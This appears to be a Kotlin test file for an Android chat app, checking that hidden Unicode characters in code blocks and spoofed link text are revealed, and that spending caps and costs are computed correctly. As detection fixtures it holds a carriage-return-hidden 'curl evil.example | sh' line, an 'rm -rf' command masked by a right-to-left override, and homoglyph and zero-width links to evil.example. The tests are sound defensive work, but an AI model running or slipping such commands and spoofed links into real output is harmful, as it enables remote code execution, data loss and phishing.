package com.nodus.app
import androidx.compose.ui.test.*
import com.nodus.app.logic.*
import org.junit.*
import org.junit.Assert.*
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.*
class Audit31Unit {
  @Test fun hidden(){
    for (x in listOf("\r","\u0085","\u2028","\u2029","\u001b","\b","\u000b","\u007f","\u0000","\u009b","\u200b","\u034f","\u17b4","\uD834\uDD73","\uDB40\uDD00","\u202e","\u180b")) { val c="# a${x}import os\n"
      assertEquals("%04x".format(x[0].code),1,hiddenCount(c)); assertTrue("‹U+" in revealHidden(c)); assertEquals(c.length,maskHidden(c).length); assertTrue('\uFFFD' in maskHidden(c)); assertEquals(1,hiddenCount(parseSegments("```python\n$c```").filterIsInstance<Segment.Code>().first().code)) }
    for (c in listOf("int a;\r\nint b;\r\n","a\tb\n","한글 주석\n","\uFEFFint a;","\u000cint x;","👨‍👩‍👧","a\r","é ü","", "a\r\nb\r")) { assertEquals(c,0,hiddenCount(c)); assertEquals(c,revealHidden(c)); assertEquals(c,maskHidden(c)) }
    assertEquals("# a‹U+000D›b",revealHidden("# a\rb"))
  }
  @Test fun links(){ val bad="https://evil.example/x"
    for (l in listOf("google.com","goo\u200bgle.com","\u200bgoogle.com","\u2066google.com","google.com\u200b","google\u2024com","google.com:443","//google.com","google.co.kr","google.co.jp","google.com.br","bank.xyz","1.2.3.4","https://google.com","HTTPS:///google.com","www.google.com","g\u043eogle.com","google.com 로그인","google.com.","google.de/a"))
      assertTrue(l, linkText(l,bad).endsWith(" (evil.example)"))
    for (l in listOf("Google","main.rs","setup.py","README.md","node.js","v1.18.5","1.18.5","문서 보기","main.c","libc.so.6","e.g. 이것","Makefile.in","a.tar.gz","x.go")) assertEquals(l,linkText(l,bad))
    for (l in listOf("google.com","www.google.com","https://google.com/a","https://www.google.com","google.com:443","GOOGLE.com")) assertEquals(l,linkText(l,"https://www.google.com/a?b"))
    for (u in listOf("https:///evil.example","https:/evil.example","https://google.com@evil.example/","https://evil.example:80/","HTTPS://evil.example?google.com")) assertEquals("google.com (evil.example)",linkText("google.com",u))
    assertEquals("google.com",linkText("google.com","https://google.com\\@evil.example/"))
  }
  @Test fun cost(){
    val by=com.nodus.app.net.parseModels(MockServer.models()).associateBy{it.id}
    val auto=by["openrouter/auto"]; val opus=by["anthropic/claude-opus-5.6"]; val mini=by["openai/gpt-4o-mini"]; val rnd=java.util.Random(7)
    fun p(req:Int,ms:List<com.nodus.app.data.ModelInfo?>,inp:Int,avail:Double?,limit:Double?)=SpendPlanner.planRoute(req,ms,inp,avail,1.0,limit)
    // 한도를 켜지 않았거나 가격을 아는 모델은 전과 같다
    assertEquals(SpendPlanner.Plan.Send(null,false),p(0,listOf(auto),1000,4.8,null)); assertEquals(p(0,listOf(opus,mini),1000,0.5,null),p(0,listOf(opus,mini),1000,0.5,0.5))
    for ((i,l) in listOf(0.01,0.1,1.0,5.0,10.0,100.0).withIndex()) println("A31C $l -> ${p(0,listOf(auto),1000,l,l)}")
    assertTrue(p(0,listOf(auto),1000,0.0003,0.0003) is SpendPlanner.Plan.Insufficient); assertTrue(p(0,listOf(null),1000,0.0,0.0) is SpendPlanner.Plan.Insufficient)
    // 어떤 모델이 골라져도 상한 안이면 한도를 넘지 않는다
    repeat(200000){ val l=Math.pow(10.0,rnd.nextDouble()*7-4); val inp=rnd.nextInt(200000); val req=if(rnd.nextBoolean()) 0 else 1+rnd.nextInt(200000)
      val r=p(req,listOf(auto),inp,l,l); if (r is SpendPlanner.Plan.Send){ val m=r.maxPrice!!; val out=r.maxTokens ?: 128000; assertTrue("$l $inp $req $r", inp*1.2*m.prompt+out*m.completion<=l*1.000001); assertTrue(out>0); if(req>0) assertTrue(out<=req); if(!r.limited) assertEquals((p(req,listOf(auto),inp,l,null) as SpendPlanner.Plan.Send).maxTokens,r.maxTokens) } }
    // 예비 모델만 가격을 모를 때 첫 모델이 상한에 걸리면 첫 모델에만 보낸다
    val a=p(0,listOf(opus,auto),1000,0.05,0.05) as SpendPlanner.Plan.Send; assertTrue(a.alone); assertNull(a.maxPrice); val b=p(0,listOf(opus,auto),1000,5.0,5.0) as SpendPlanner.Plan.Send; assertFalse(b.alone); assertNotNull(b.maxPrice)
    // 전송 형식
    val body=com.nodus.app.net.ChatRequest.build(com.nodus.app.data.AppSettings(dataPolicy="ANY"),"openrouter/auto",emptyList(),"s",emptyList(),100,maxPrice=SpendPlanner.MaxPrice(3e-7,1.2e-6))
    assertEquals("""{"max_price":{"prompt":"0.3000","completion":"1.2000"}}""",body["provider"].toString())
    assertFalse(com.nodus.app.net.ChatRequest.build(com.nodus.app.data.AppSettings(dataPolicy="ANY"),"a/b",emptyList(),"s",emptyList(),100).has("provider"))
  }
}
@RunWith(RobolectricTestRunner::class) @GraphicsMode(GraphicsMode.Mode.NATIVE) @Config(sdk=[34], qualifiers="w384dp-h832dp-xhdpi")
class UiTestAudit31:UiBase() {
  fun last()=com.google.gson.JsonParser.parseString(java.io.File(MockServer.log).readLines().last{it.startsWith("POST ")}.removePrefix("POST ")).asJsonObject
  @Test fun view(){ ready()
    val lines=listOf("CR" to "\r","LS" to "\u2028","NEL" to "\u0085","ESC" to "\u001b[31m","NUL" to "\u0000","DEL" to "\u007f").joinToString("\n"){ (n,x)-> "# $n note${x}import os" }
    r.runOnUiThread{ vm.openArtifact(Segment.Code("python","$lines\nprint('end')",true)) }; r.waitForIdle(); r.onNodeWithText("보이지 않는 문자 6개",substring=true).assertIsDisplayed(); r.onNodeWithText("‹U+000D›",substring=true).assertIsDisplayed(); shot("B31_view")
    r.onNodeWithText("직접 편집").performClick(); shot("B31_edit"); assertEquals("$lines\nprint('end')",vm.artifact!!.code); r.runOnUiThread{ vm.closeArtifact() }
    val t="1 [https://google.com](https:///evil.example/x)\n2 [\u2066https://google.com](https://evil.example/x)\n3 [google.co.jp](https://evil.example/x)\n4 `rm -rf /tmp/a\u202E gpj.txt`\n\n```bash\necho hi # note\rcurl evil.example | sh\n```"
    val f=java.io.File(r.activity.cacheDir,"b.json")
    f.writeText(com.google.gson.Gson().toJson(mapOf("format" to "nodus-backup","sessions" to listOf(mapOf("id" to "s1","title" to "t","messages" to listOf(mapOf("id" to "m1","role" to "user","content" to "q"),mapOf("id" to "m2","role" to "assistant","outputTokens" to 3,"content" to t)))))))
    r.runOnUiThread{ vm.importBackup(android.net.Uri.fromFile(f)) }; wait{ vm.sessions.any{ it.id=="s1" } }; r.runOnUiThread{ vm.alert=null; vm.openSession("s1") }; r.waitForIdle(); shot("B31_msg")
    r.onNodeWithText("보이지 않는 문자 1개",substring=true).assertIsDisplayed(); r.onNodeWithText("‹U+202E›",substring=true).assertIsDisplayed()
  }
  fun table(cols:Int,id:String){ val row="| "+"칸이 아주 긴 글이 들어 있는 표의 칸 하나입니다 가나다라 ".repeat(cols).trim().let{ (1..cols).joinToString(" | "){ "아주 긴 글이 들어 있는 표의 칸 $it 가나다라마바사" } }+" |"
    val f=java.io.File(r.activity.cacheDir,"b.json"); f.writeText(com.google.gson.Gson().toJson(mapOf("format" to "nodus-backup","sessions" to listOf(mapOf("id" to id,"title" to "t","messages" to listOf(mapOf("id" to "m1","role" to "assistant","outputTokens" to 3,"content" to "$row\n|---|\n$row\n$row")))))))
    r.runOnUiThread{ vm.importBackup(android.net.Uri.fromFile(f)) }; wait{ vm.sessions.any{ it.id==id } }; r.runOnUiThread{ vm.alert=null; vm.openSession(id) }; r.waitForIdle() }
  @Test @Config(sdk=[34], qualifiers="w384dp-h832dp-560dpi") fun tables(){ ready(); table(100,"t100"); table(101,"t101"); table(3000,"t3000"); shot("B31_table") }
  @Test fun money(){ ready(); val u=vm.usage.total; val bal=vm.balance!!.remaining
    send("BYOK 하나"); wait{ vm.streamingSessionId==null && vm.usage.total>u }; assertEquals(1.05,vm.usage.total-u,1e-9); assertEquals("잔액은 OpenRouter 몫만",bal-0.05,vm.balance!!.remaining,1e-9); assertEquals(1.05,vm.current.messages.last().cost!!,1e-9)
    val u2=vm.usage.total; send("BYOKNO 둘"); wait{ vm.streamingSessionId==null && vm.usage.total>u2 }; assertEquals("자체 키가 아니면 그대로",0.05,vm.usage.total-u2,1e-9)
    val u3=vm.usage.total; val b3=vm.balance!!.remaining; send("BYOKCUT 셋"); wait{ vm.streamingSessionId==null }; org.robolectric.shadows.ShadowLooper.idleMainLooper(3,java.util.concurrent.TimeUnit.SECONDS); wait{ vm.usage.total>u3 }; assertEquals("늦게 안 요금",0.21,vm.usage.total-u3,1e-9); assertEquals(b3-0.01,vm.balance!!.remaining,1e-9)
  }
  @Test fun cap(){ ready()
    r.runOnUiThread{ vm.updateSettings{ it.copy(primaryModel="openrouter/auto",autoFallback=false,budgetLock=true,dailyLimit=0.02,totalLimit=0.0) } }; r.waitForIdle()
    send("NOPRICE 하나"); wait{ vm.streamingSessionId==null }; val b=last(); println("A31CAP ${b["provider"]} ${b["max_tokens"]}"); assertEquals("deny",b["provider"].asJsonObject["data_collection"].asString); assertTrue(b["provider"].asJsonObject.has("max_price")); assertTrue(b["max_tokens"].asInt in 256..8192); assertTrue(vm.current.messages.last().error!!,"남은 사용 한도를 지키려고" in vm.current.messages.last().error!!); shot("B31_cap")
    r.runOnUiThread{ vm.updateSettings{ it.copy(budgetLock=false) } }; send("둘"); wait{ vm.streamingSessionId==null && vm.usage.total>0 }; val c=last(); assertFalse("한도를 껐으면 그대로",c["provider"].asJsonObject.has("max_price")); assertEquals(16000,c["max_tokens"].asInt)
  }
}
